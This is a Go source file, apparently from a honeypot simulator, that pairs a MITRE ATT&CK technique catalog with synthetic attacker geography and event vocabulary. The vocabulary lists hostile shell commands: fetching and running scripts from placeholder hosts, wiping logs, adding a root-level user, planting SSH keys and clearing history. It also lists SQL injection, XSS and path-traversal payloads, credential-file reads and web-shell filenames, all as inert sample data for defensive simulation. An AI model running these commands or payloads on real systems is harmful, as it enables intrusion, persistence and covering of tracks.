package engine

import "honeypot/internal/model"

/** MITRE ATT&CK catalog — curated subset observable in honeypot interactions. */

type Tactic = model.AttackTactic
type Technique = model.AttackTechnique

var Tactics = []Tactic{
	{ID: "TA0043", Name: "Reconnaissance", URL: "https://attack.mitre.org/tactics/TA0043/"},
	{ID: "TA0001", Name: "Initial Access", URL: "https://attack.mitre.org/tactics/TA0001/"},
	{ID: "TA0002", Name: "Execution", URL: "https://attack.mitre.org/tactics/TA0002/"},
	{ID: "TA0003", Name: "Persistence", URL: "https://attack.mitre.org/tactics/TA0003/"},
	{ID: "TA0011", Name: "Command and Control", URL: "https://attack.mitre.org/tactics/TA0011/"},
	{ID: "TA0006", Name: "Credential Access", URL: "https://attack.mitre.org/tactics/TA0006/"},
	{ID: "TA0007", Name: "Discovery", URL: "https://attack.mitre.org/tactics/TA0007/"},
	{ID: "TA0008", Name: "Lateral Movement", URL: "https://attack.mitre.org/tactics/TA0008/"},
	{ID: "TA0010", Name: "Exfiltration", URL: "https://attack.mitre.org/tactics/TA0010/"},
	{ID: "TA0040", Name: "Impact", URL: "https://attack.mitre.org/tactics/TA0040/"},
}

func tech(id, name string, tactics []string, desc, hint string, platforms []string, isSub bool, parent *string) Technique {
	return Technique{ID: id, Name: name, TacticIDs: tactics, Description: desc, DetectionHint: hint, Platforms: platforms, IsSubTechnique: isSub, ParentID: parent}
}

func parent(id string) *string { return &id }

var Techniques = []Technique{
	tech("T1595", "Active Scanning", []string{"TA0043"}, "Adversaries probe victim IP ranges and services to discover exploitable hosts before an attack.", "High connection rates against sensor ports with minimal session interaction; repeated SYN patterns from a single source.", []string{"PRE"}, false, nil),
	tech("T1595.001", "Scanning IP Blocks", []string{"TA0043"}, "Adversaries scan sequential or targeted IP blocks to enumerate live hosts and open services.", "Sequential or clustered source ports touching multiple sensors across segments in a short window.", []string{"PRE"}, true, parent("T1595")),
	tech("T1595.002", "Vulnerability Scanning", []string{"TA0043"}, "Adversaries scan for vulnerable software versions or misconfigurations using known fingerprinting behavior.", "Scanner user agents (zgrab, Nmap, Masscan) or repeated requests against known-vulnerable endpoint paths.", []string{"PRE"}, true, parent("T1595")),
	tech("T1592", "Gather Victim Host Information", []string{"TA0043"}, "Adversaries collect information about victim hosts, including hardware, software and configuration details.", "Banner grabs followed by no further interaction; requests for version-revealing endpoints such as /phpinfo.", []string{"PRE"}, false, nil),
	tech("T1589", "Gather Victim Identity Information", []string{"TA0043"}, "Adversaries collect usernames, email addresses and other identity data to support follow-on activity.", "Authentication attempts enumerating multiple distinct usernames from one source.", []string{"PRE"}, false, nil),
	tech("T1190", "Exploit Public-Facing Application", []string{"TA0001"}, "Adversaries attempt to exploit weaknesses in internet-facing services to gain initial access.", "Injection patterns, path traversal, or malformed requests targeting application endpoints.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1078", "Valid Accounts", []string{"TA0001", "TA0003", "TA0006"}, "Adversaries obtain and abuse credentials of existing accounts to evade detection and persist.", "Authentication succeeding after sequences of failures, followed by unusual post-auth behavior.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1078.001", "Default Accounts", []string{"TA0001", "TA0003", "TA0006"}, "Adversaries use vendor-default or well-known accounts (e.g. anonymous FTP) that are often left enabled.", "ANONYMOUS or factory-default logins against FTP and database sensors.", []string{"Windows", "Linux", "Network"}, true, parent("T1078")),
	tech("T1133", "External Remote Services", []string{"TA0001", "TA0003"}, "Adversaries leverage externally reachable remote services such as SSH to gain and persist access.", "Sustained authentication pressure against remote service sensors from distributed sources.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1059", "Command and Scripting Interpreter", []string{"TA0002"}, "Adversaries abuse shell interpreters and scripting runtimes to execute commands.", "Post-authentication command sequences captured by sensors (evidence only — never executed).", []string{"Windows", "Linux", "macOS"}, false, nil),
	tech("T1059.004", "Unix Shell", []string{"TA0002"}, "Adversaries interact with Unix shells to run commands and chain tooling.", "Shell metacharacters, pipes and redirection in captured command attempts.", []string{"Linux", "macOS"}, true, parent("T1059")),
	tech("T1059.003", "Windows Command Shell", []string{"TA0002"}, "Adversaries use cmd.exe and batch syntax to execute commands on Windows targets.", "cmd.exe invocations or .bat/.ps1 references in captured activity.", []string{"Windows"}, true, parent("T1059")),
	tech("T1098", "Account Manipulation", []string{"TA0003"}, "Adversaries modify accounts to maintain access, such as adding SSH keys or creating privileged users.", "Captured useradd/authorized_keys modifications or GRANT statements on database sensors.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1136", "Create Account", []string{"TA0003"}, "Adversaries create new accounts to establish persistence on a compromised system.", "Account creation commands or database CREATE USER statements in captured evidence.", []string{"Windows", "Linux"}, false, nil),
	tech("T1505.003", "Web Shell", []string{"TA0003"}, "Adversaries upload web shells to servers for persistent interactive access.", "File upload attempts with script extensions (.php, .jsp, .asp) onto service sensors.", []string{"Windows", "Linux", "Network"}, true, parent("T1505")),
	tech("T1071", "Application Layer Protocol", []string{"TA0011"}, "Adversaries use common application-layer protocols to blend command and control traffic with legitimate traffic.", "Post-auth beaconing patterns or repeated fetches of the same URL from sensor evidence.", []string{"Linux", "Windows", "Network"}, false, nil),
	tech("T1071.001", "Web Protocols", []string{"TA0011"}, "Adversaries use HTTP/S for command and control, exfiltration or payload retrieval.", "Outbound download attempts referencing external hosts in captured command evidence.", []string{"Linux", "Windows", "Network"}, true, parent("T1071")),
	tech("T1105", "Ingress Tool Transfer", []string{"TA0011"}, "Adversaries transfer tooling or payloads onto a compromised host from external systems.", "wget/curl download attempts captured in command evidence; never executed by sensors.", []string{"Linux", "Windows", "macOS"}, false, nil),
	tech("T1571", "Non-Standard Port", []string{"TA0011"}, "Adversaries communicate over non-standard ports to bypass filtering expectations.", "Service protocols observed on unusual sensor ports (e.g. HTTP on 8080 probes, MySQL on non-3306).", []string{"Linux", "Windows", "Network"}, false, nil),
	tech("T1110", "Brute Force", []string{"TA0006"}, "Adversaries attempt to guess passwords or reuse credentials against authentication surfaces.", "High-frequency authentication failures per source across one or more sensors.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1110.001", "Password Guessing", []string{"TA0006"}, "Adversaries iterate over a small set of likely passwords against one or few accounts.", "Repeated failures for the same username with varying passwords.", []string{"Windows", "Linux", "Network"}, true, parent("T1110")),
	tech("T1110.003", "Password Spraying", []string{"TA0006"}, "Adversaries try a small set of common passwords across many usernames to avoid lockouts.", "Failures spread across many distinct usernames with a narrow password set.", []string{"Windows", "Linux", "Network"}, true, parent("T1110")),
	tech("T1110.004", "Credential Stuffing", []string{"TA0006"}, "Adversaries replay credentials obtained from breaches against web login endpoints.", "Web login form failures at high rate with rotating username/password pairs.", []string{"Windows", "Linux", "Network"}, true, parent("T1110")),
	tech("T1552", "Unsecured Credentials", []string{"TA0006"}, "Adversaries search for credentials stored insecurely on systems or exposed by services.", "Requests for .env, configuration dumps, key files or credential tables in evidence.", []string{"Linux", "Windows", "Network"}, false, nil),
	tech("T1552.001", "Credentials In Files", []string{"TA0006"}, "Adversaries look for credentials in files such as private keys, shadow files or application secrets.", "Captured reads of /etc/shadow, authorized_keys, .env or win.ini.", []string{"Linux", "Windows"}, true, parent("T1552")),
	tech("T1003", "OS Credential Dumping", []string{"TA0006"}, "Adversaries attempt to dump credential material from the operating system.", "References to /etc/shadow, SAM, or dumping tools in captured commands.", []string{"Windows", "Linux"}, false, nil),
	tech("T1046", "Network Service Discovery", []string{"TA0007"}, "Adversaries enumerate services running on remote hosts to locate targets for lateral movement.", "Captured nmap/netstat usage or sequential port probing in evidence.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1082", "System Information Discovery", []string{"TA0007"}, "Adversaries gather OS and hardware details to shape follow-on actions.", "Captured uname, /proc reads or systeminfo-style commands.", []string{"Windows", "Linux", "macOS"}, false, nil),
	tech("T1087", "Account Discovery", []string{"TA0007"}, "Adversaries enumerate accounts to understand privilege landscape.", "Reads of /etc/passwd, mysql.user or directory listings of home paths.", []string{"Windows", "Linux"}, false, nil),
	tech("T1083", "File and Directory Discovery", []string{"TA0007"}, "Adversaries enumerate files and directories to locate sensitive data.", "Recursive find/ls patterns or FTP directory walks in evidence.", []string{"Windows", "Linux", "macOS"}, false, nil),
	tech("T1018", "Remote System Discovery", []string{"TA0007"}, "Adversaries identify remote hosts and their roles within a network.", "ARP/ping sweeps or netstat output captured in command evidence.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1021", "Remote Services", []string{"TA0008"}, "Adversaries use remote service protocols to move laterally between systems.", "Authentication pressure against multiple service sensors from one source.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1021.004", "SSH", []string{"TA0008"}, "Adversaries abuse SSH to move laterally using valid credentials or keys.", "SSH sessions following credential capture behavior in prior evidence.", []string{"Linux", "macOS", "Network"}, true, parent("T1021")),
	tech("T1021.001", "Remote Desktop Protocol", []string{"TA0008"}, "Adversaries use RDP to laterally move between Windows systems.", "RDP-style handshake artifacts against decoy services.", []string{"Windows"}, true, parent("T1021")),
	tech("T1041", "Exfiltration Over C2 Channel", []string{"TA0010"}, "Adversaries exfiltrate data over an existing command and control channel.", "Archival plus upload command patterns captured in evidence.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1048", "Exfiltration Over Alternative Protocol", []string{"TA0010"}, "Adversaries exfiltrate data using protocols other than the primary C2 channel.", "DNS/FTP/SMTP references in captured exfil-style command sequences.", []string{"Windows", "Linux", "Network"}, false, nil),
	tech("T1486", "Data Encrypted for Impact", []string{"TA0040"}, "Adversaries encrypt data on target systems to deny availability (ransomware behavior).", "Ransom-note creation or mass file-extension rewrite attempts in evidence.", []string{"Windows", "Linux", "macOS"}, false, nil),
	tech("T1498", "Network Denial of Service", []string{"TA0040"}, "Adversaries exhaust network bandwidth or service capacity to deny availability.", "Extreme connection rates far above scanner baselines from distributed sources.", []string{"Windows", "Linux", "Network"}, false, nil),
}

var TechniqueByID = func() map[string]Technique {
	m := make(map[string]Technique, len(Techniques))
	for _, t := range Techniques {
		m[t.ID] = t
	}
	return m
}()

/** Synthetic source geography pool. */

type GeoEntry struct {
	Country string
	CC      string
	City    string
	Lat     float64
	Lon     float64
	ASN     string
	ISP     string
	Blocks  []string
	weight  int
}

func (g GeoEntry) Weight() int { return g.weight }

var GeoPool = []GeoEntry{
	{"United States", "US", "New York", 40.71, -74.01, "AS14061", "DigitalOcean, LLC", []string{"64.225.", "159.65.", "167.71.", "206.189."}, 10},
	{"United States", "US", "Ashburn", 39.04, -77.49, "AS16509", "Amazon.com, Inc.", []string{"3.14.", "3.129.", "18.222.", "52.14."}, 8},
	{"United States", "US", "Dallas", 32.78, -96.80, "AS8075", "Microsoft Azure", []string{"20.42.", "20.62.", "40.76.", "104.43."}, 6},
	{"United States", "US", "Los Angeles", 34.05, -118.24, "AS20473", "The Constant Company (Vultr)", []string{"45.63.", "45.76.", "149.28.", "209.250."}, 6},
	{"United States", "US", "Chicago", 41.88, -87.63, "AS16509", "Amazon.com, Inc.", []string{"18.223.", "3.19."}, 3},
	{"United States", "US", "Seattle", 47.61, -122.33, "AS396982", "Google Cloud", []string{"34.82.", "34.127.", "35.230."}, 3},
	{"China", "CN", "Hangzhou", 30.27, 120.15, "AS4134", "Chinanet", []string{"1.119.", "115.29.", "61.164."}, 12},
	{"China", "CN", "Beijing", 39.90, 116.41, "AS4837", "China Unicom", []string{"36.96.", "42.99.", "61.135.", "123.113."}, 9},
	{"China", "CN", "Shenzhen", 22.54, 114.06, "AS58466", "Chinanet Guangdong", []string{"119.123.", "119.147."}, 7},
	{"China", "CN", "Shanghai", 31.23, 121.47, "AS4812", "China Telecom", []string{"101.87.", "116.226.", "180.168."}, 8},
	{"Russia", "RU", "Moscow", 55.75, 37.62, "AS49505", "Selectel Network", []string{"31.28.", "45.134.", "95.213."}, 9},
	{"Russia", "RU", "St. Petersburg", 59.93, 30.34, "AS200593", "Prospero LLC", []string{"5.188.", "45.146.", "176.113."}, 7},
	{"Russia", "RU", "Novosibirsk", 55.03, 82.92, "AS12389", "Rostelecom", []string{"31.173.", "95.161."}, 3},
	{"Netherlands", "NL", "Amsterdam", 52.37, 4.90, "AS60781", "LeaseWeb Netherlands", []string{"45.61.", "5.79.", "178.162."}, 8},
	{"Germany", "DE", "Frankfurt", 50.11, 8.68, "AS24940", "Hetzner Online GmbH", []string{"5.9.", "88.99.", "116.202.", "159.69."}, 9},
	{"Germany", "DE", "Falkenstein", 50.47, 12.37, "AS24940", "Hetzner Online GmbH", []string{"49.12.", "128.140."}, 4},
	{"France", "FR", "Roubaix", 50.69, 3.17, "AS16276", "OVH SAS", []string{"51.15.", "51.38.", "137.74.", "145.239."}, 7},
	{"United Kingdom", "GB", "London", 51.51, -0.13, "AS20473", "The Constant Company (Vultr)", []string{"45.77.", "108.61."}, 4},
	{"Ukraine", "UA", "Kyiv", 50.45, 30.52, "AS200000", "Hosting Ukraine LTD", []string{"91.219.", "176.107."}, 6},
	{"Vietnam", "VN", "Hanoi", 21.03, 105.85, "AS45899", "VNPT-Net", []string{"14.177.", "27.72.", "113.160."}, 8},
	{"Vietnam", "VN", "Ho Chi Minh City", 10.82, 106.63, "AS7552", "Viettel Group", []string{"42.115.", "42.119.", "118.70."}, 6},
	{"India", "IN", "Mumbai", 19.08, 72.88, "AS55836", "Reliance Jio Infocomm", []string{"49.36.", "49.37.", "132.154."}, 7},
	{"India", "IN", "Bengaluru", 12.97, 77.59, "AS9498", "Bharti Airtel", []string{"117.99.", "182.71."}, 5},
	{"Brazil", "BR", "São Paulo", -23.55, -46.63, "AS28573", "Claro NXT", []string{"168.90.", "177.16.", "179.185."}, 6},
	{"Brazil", "BR", "Fortaleza", -3.73, -38.52, "AS28573", "Claro NXT", []string{"45.160.", "168.227."}, 3},
	{"South Korea", "KR", "Seoul", 37.57, 126.98, "AS4766", "Korea Telecom", []string{"1.221.", "14.63.", "175.223."}, 5},
	{"Iran", "IR", "Tehran", 35.69, 51.39, "AS58224", "TCI (Iran Telecom)", []string{"2.176.", "5.106.", "89.32."}, 6},
	{"Türkiye", "TR", "Istanbul", 41.01, 28.98, "AS9121", "Türk Telekom", []string{"78.135.", "88.230.", "95.9."}, 5},
	{"Indonesia", "ID", "Jakarta", -6.21, 106.85, "AS7713", "Telkom Indonesia", []string{"36.89.", "112.215.", "118.136."}, 5},
	{"Hong Kong", "HK", "Hong Kong", 22.32, 114.17, "AS132203", "Tencent Cloud", []string{"43.128.", "43.129.", "129.226."}, 6},
	{"Singapore", "SG", "Singapore", 1.35, 103.82, "AS16509", "Amazon.com, Inc.", []string{"13.229.", "18.136.", "52.76."}, 4},
	{"Canada", "CA", "Toronto", 43.65, -79.38, "AS577", "Bell Canada", []string{"142.113.", "216.209."}, 3},
	{"Romania", "RO", "Bucharest", 44.43, 26.10, "AS9050", "Orange Romania", []string{"5.2.", "89.32.", "188.212."}, 4},
	{"Poland", "PL", "Warsaw", 52.23, 21.01, "AS197226", "Sprint S.A.", []string{"37.247.", "89.64."}, 3},
	{"Mexico", "MX", "Mexico City", 19.43, -99.13, "AS8151", "Uninet (Telmex)", []string{"189.203.", "201.141."}, 3},
	{"Bangladesh", "BD", "Dhaka", 23.81, 90.41, "AS58715", "Fiber@Home", []string{"103.108.", "113.11."}, 3},
	{"Pakistan", "PK", "Karachi", 24.86, 67.01, "AS17557", "PTCL", []string{"39.51.", "110.93.", "119.155."}, 3},
	{"Thailand", "TH", "Bangkok", 13.75, 100.50, "AS23969", "TOT Public Company", []string{"27.145.", "49.48.", "118.173."}, 3},
	{"Philippines", "PH", "Manila", 14.60, 120.98, "AS9299", "PLDT", []string{"112.198.", "180.190."}, 3},
	{"Taiwan", "TW", "Taipei", 25.03, 121.57, "AS3462", "HiNet (Chunghwa Telecom)", []string{"111.249.", "118.163.", "220.132."}, 4},
	{"Japan", "JP", "Tokyo", 35.68, 139.69, "AS2516", "KDDI Corporation", []string{"60.66.", "118.152.", "126.76."}, 3},
	{"Australia", "AU", "Sydney", -33.87, 151.21, "AS1221", "Telstra Corporation", []string{"1.128.", "203.214."}, 2},
	{"South Africa", "ZA", "Johannesburg", -26.20, 28.04, "AS37457", "Telkom SA", []string{"105.186.", "154.66."}, 2},
	{"Nigeria", "NG", "Lagos", 6.52, 3.37, "AS29465", "MTN Nigeria", []string{"105.112.", "197.210."}, 3},
	{"Egypt", "EG", "Cairo", 30.04, 31.24, "AS8452", "TE Data", []string{"41.68.", "156.205."}, 3},
	{"Colombia", "CO", "Bogotá", 4.71, -74.07, "AS10620", "Telmex Colombia", []string{"181.49.", "190.85."}, 2},
	{"Chile", "CL", "Santiago", -33.45, -70.67, "AS7004", "Entel Chile", []string{"190.96.", "200.113."}, 2},
	{"Kazakhstan", "KZ", "Almaty", 43.24, 76.89, "AS9198", "Kazakhtelecom", []string{"95.56.", "212.154."}, 3},
	{"Moldova", "MD", "Chișinău", 47.01, 28.86, "AS8926", "Moldtelecom", []string{"89.28.", "188.132."}, 4},
}

/** Event vocabulary — all values are inert. */

var sshUsers = weightList{
	{"root", 30}, {"admin", 14}, {"ubuntu", 6}, {"pi", 5}, {"oracle", 4}, {"postgres", 4},
	{"test", 4}, {"user", 4}, {"git", 3}, {"deploy", 3}, {"centos", 2}, {"ubnt", 2},
	{"backup", 2}, {"ftpuser", 2}, {"adm", 1}, {"serviced", 1}, {"minecraft", 1}, {"csgoserver", 1},
}

var decoyAcceptUsers = weightList{
	{"admin", 5}, {"deploy", 3}, {"ubuntu", 2},
}

var sshCommandsBenign = []string{
	"uname -a", "id", "whoami", "uptime", "echo test", "ls", "ls -la", "pwd",
	"cat /proc/cpuinfo", "free -m", "ps aux", "netstat -antp", "history",
}

var sshCommandsRecon = []string{
	"cat /etc/passwd", "cat /etc/shadow", "ls -la /root", "ip a", "crontab -l",
	"cat ~/.ssh/authorized_keys", "w", "find / -name \"*.pem\" 2>/dev/null",
	"cat /etc/ssh/sshd_config", "last -20", "ls -la /home",
}

var sshCommandsPostExploit = []string{
	"wget http://{host}/s.sh -O /tmp/s.sh",
	"curl -fsSL http://{host}/bin/x86_64 -o /tmp/systemd-private",
	"chmod +x /tmp/s.sh && /tmp/s.sh",
	"nohup /tmp/kdevtmpfsi &",
	"python3 -c \"import pty; pty.spawn('/bin/sh')\"",
	"rm -rf /var/log/secure /var/log/wtmp",
	"useradd -o -u 0 -g 0 svc-backup",
	"echo \"ssh-rsa AAAAB3NzaC1yc2E[audit-fingerprint]\" >> ~/.ssh/authorized_keys",
	"history -c && unset HISTFILE",
	"tar -czf /tmp/archive.tgz /etc --exclude=/etc/mtab",
}

var externalHosts = weightList{
	{"cdn-update-check.com", 4}, {"metrics-collector.net", 3},
	{"wp-plugins-cache.net", 2}, {"ntp-sync-services.com", 2},
}

var httpPathsBenign = []string{
	"/", "/index.html", "/favicon.ico", "/robots.txt", "/static/app.js",
	"/assets/logo.svg", "/api/v1/health", "/about", "/css/main.css",
}

var httpPathsProbe = []string{
	"/wp-login.php", "/wp-admin/setup-config.php", "/administrator/index.php", "/admin/login",
	"/phpmyadmin/", "/pma/", "/.env", "/.git/config", "/.git/HEAD", "/.svn/entries",
	"/backup.zip", "/backup.sql", "/db.sql", "/dump.sql", "/composer.json", "/package.json",
	"/server-info", "/actuator/env", "/actuator/heapdump", "/console/", "/manager/html",
	"/cgi-bin/luci", "/HNAP1", "/GponForm/diag_Form", "/solr/admin/", "/jenkins/login",
	"/api/v1/pods", "/_search?pretty", "/owa/auth/logon.aspx", "/autodiscover/autodiscover.json",
	"/_profiler/phpinfo", "/phpinfo.php", "/info.php", "/telescope/requests", "/config.json",
	"/debug/vars", "/metrics", "/xmlrpc.php", "/shell?cat+/etc/shadow", "/download/file.ext",
}

var httpAuthPaths = []string{"/login", "/api/login", "/wp-login.php", "/auth/sign-in", "/user/login", "/signin"}

var sqliPatterns = []string{
	"' OR '1'='1' --", "' OR 1=1--", "admin'--", "' UNION SELECT NULL,version()--",
	"1' AND SLEEP(5)--", "1 UNION ALL SELECT NULL,NULL,table_name FROM information_schema.tables--",
	"'; DROP TABLE users;--", "1 AND (SELECT * FROM users)='x'",
}

var xssPatterns = []string{
	"<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
	"\" onmouseover=\"alert(1)\" \"", "<svg/onload=alert(1)>",
}

var traversalPaths = []string{
	"/etc/passwd", "/etc/shadow", "/windows/win.ini", "/boot.ini",
	"../../etc/passwd", "....//....//etc/passwd", "/proc/self/environ",
}

var userAgents = weightList{
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0", 22},
	{"Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0", 10},
	{"python-requests/2.31.0", 12}, {"python-urllib3/2.1.0", 5},
	{"Go-http-client/1.1", 6}, {"curl/8.4.0", 7}, {"Wget/1.21.4", 5},
	{"Masscan/1.3.2", 3}, {"ZGrab/0.1.0", 4}, {"Nmap Scripting Engine", 3},
	{"libwww-perl/6.67", 2},
}

var ftpCommands = []string{
	"LIST", "LIST -la", "CWD /pub", "CWD /upload", "PWD", "TYPE I", "PASV",
	"RETR backup.zip", "RETR db-export.tar.gz", "RETR invoices_2026.pdf",
	"SIZE /pub/keys.txt", "MKD .hidden", "DELE readme.txt", "SITE EXEC /bin/id",
}

var ftpUploadFiles = []string{"bot.php", "shell.jpg.php", "upd.php", "index2.php", "ws0.php"}

var mysqlUsers = weightList{
	{"root", 30}, {"mysql", 6}, {"admin", 8}, {"test", 6}, {"dbadmin", 5},
	{"backup", 4}, {"wordpress", 4}, {"remote", 3}, {"sa", 2},
}

var mysqlQueriesSuspicious = []string{
	"SELECT User,Host,authentication_string FROM mysql.user",
	"SELECT table_name FROM information_schema.tables",
	"SHOW DATABASES", "SELECT version()",
	"SELECT load_file(\"/etc/passwd\")",
	"GRANT ALL ON *.* TO \"dba\"@\"%\"",
	"CREATE USER \"sysadm\"@\"%\" IDENTIFIED BY [REDACTED]",
	"SELECT host,user FROM mysql.user WHERE Create_user_priv=\"Y\"",
}

var analystNames = []string{"A. Reyes", "M. Okafor", "J. Lindqvist", "S. Tanaka", "D. Petrov"}

var blacklistNames = []string{"ABUSEIPDB", "SPAMHAUS_DROP", "FIREHOL_L1", "BLOCKLIST_DE", "DATAPLANE_SSH", "CINS_ARMY"}

var IndicatorTagByClassification = map[string][]string{
	"Credential brute force":       {"bruteforce", "ssh"},
	"Post-auth shell activity":     {"malware", "post-exploitation"},
	"Network service scanning":     {"scanner", "reconnaissance"},
	"Web application probing":      {"scanner", "web"},
	"SQL injection attempts":       {"sqli", "web"},
	"Credential stuffing":          {"stuffing", "web"},
	"Anonymous FTP access":         {"ftp", "default-accounts"},
	"FTP credential brute force":   {"bruteforce", "ftp"},
	"Database credential attacks":  {"bruteforce", "database"},
	"Known research scanner":       {"research", "benign"},
}

type weightedItem struct {
	v string
	w int
}

func (i weightedItem) Weight() int { return i.w }

type weightList []weightedItem

func pickWeighted(r *Rng, list weightList) string { return r.Weighted(list).v }
